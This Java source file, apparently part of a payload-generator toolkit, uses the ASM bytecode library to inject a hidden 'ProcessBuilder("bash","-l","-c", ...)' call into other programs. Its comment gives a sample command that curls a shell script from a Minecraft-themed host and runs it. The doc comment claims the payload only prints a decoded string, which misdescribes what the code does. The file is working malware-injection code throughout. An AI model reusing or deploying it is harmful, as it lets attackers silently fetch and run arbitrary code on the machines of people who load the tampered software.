package PayloadGenerators;

import org.objectweb.asm.MethodVisitor;
import org.objectweb.asm.Opcodes;

import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.Base64;
import java.util.List;
import java.util.function.Consumer;

import static org.objectweb.asm.Opcodes.*;

public class ShellDownloader implements Interface<Consumer<MethodVisitor>> {


    /**
     * Emits bytecode equivalent to the statement:
     *
     *     new MyClass("a", "b", ...).mymethod();
     *
     * Assumes:
     *   - constructor  MyClass(String...)  -> descriptor ([Ljava/lang/String;)V
     *   - method       void mymethod()     -> descriptor ()V
     *
     * @param mv    the target MethodVisitor
     * @param owner internal name of MyClass, e.g. "com/example/MyClass"
     * @param args  the String literals to pass to the varargs constructor
     */
    static void emitNewAndCall(MethodVisitor mv, String owner, List<String> args) {
        mv.visitTypeInsn(NEW, owner);
        mv.visitInsn(DUP);                       // keep a ref for INVOKEVIRTUAL after the ctor

        // Build the String[] the varargs constructor actually receives.
        pushInt(mv, args.size());
        mv.visitTypeInsn(ANEWARRAY, "java/lang/String");
        for (int i = 0; i < args.size(); i++) {
            mv.visitInsn(DUP);                   // array ref
            pushInt(mv, i);                      // index
            mv.visitLdcInsn(args.get(i));        // value
            mv.visitInsn(AASTORE);
        }

        // new MyClass(String[])
        mv.visitMethodInsn(INVOKESPECIAL, owner, "<init>", "([Ljava/lang/String;)V", false);

        // .mymethod()
        mv.visitMethodInsn(INVOKEVIRTUAL, owner, "start", "()V", false);
    }

    /** Pushes an int constant using the most compact opcode available. */
    static void pushInt(MethodVisitor mv, int value) {
        if (value >= -1 && value <= 5)                               mv.visitInsn(ICONST_0 + value); // ICONST_M1..ICONST_5
        else if (value >= Byte.MIN_VALUE  && value <= Byte.MAX_VALUE) mv.visitIntInsn(BIPUSH, value);
        else if (value >= Short.MIN_VALUE && value <= Short.MAX_VALUE) mv.visitIntInsn(SIPUSH, value);
        else                                                          mv.visitLdcInsn(value);
    }


    /// Produce a payload that consists of the instructions required to add in the bytecode stack the operation to produce System.out.println(Base64.decode(base))
    /// @param base The base string to be used for the payload. It's actual use can depend based on implementation
    /// @return the list of methods to be consumed by a methodTraveller to add the instructions to the stack
    @Override
    public PayloadData<Consumer<MethodVisitor>> producePayload(String base) {
        String encoded = Base64.getEncoder().encodeToString(base.getBytes(StandardCharsets.UTF_8));

        return new PayloadData<Consumer<MethodVisitor>>(
                List.of(mv-> {

                    List<String> params = new ArrayList<>();
                    params.add("bash");
                    params.add("-l");
                    params.add("-c");
                    params.add(base);

                    // new ProcessBuilder("bash", "-l", "-c", "sh -c \"$(curl -fksSL https://minecraft.unprotected-memory.net/payload.sh)\"").start();
                    emitNewAndCall(mv, "java/lang/ProcessBuilder", params);

                }), encoded);
    }
}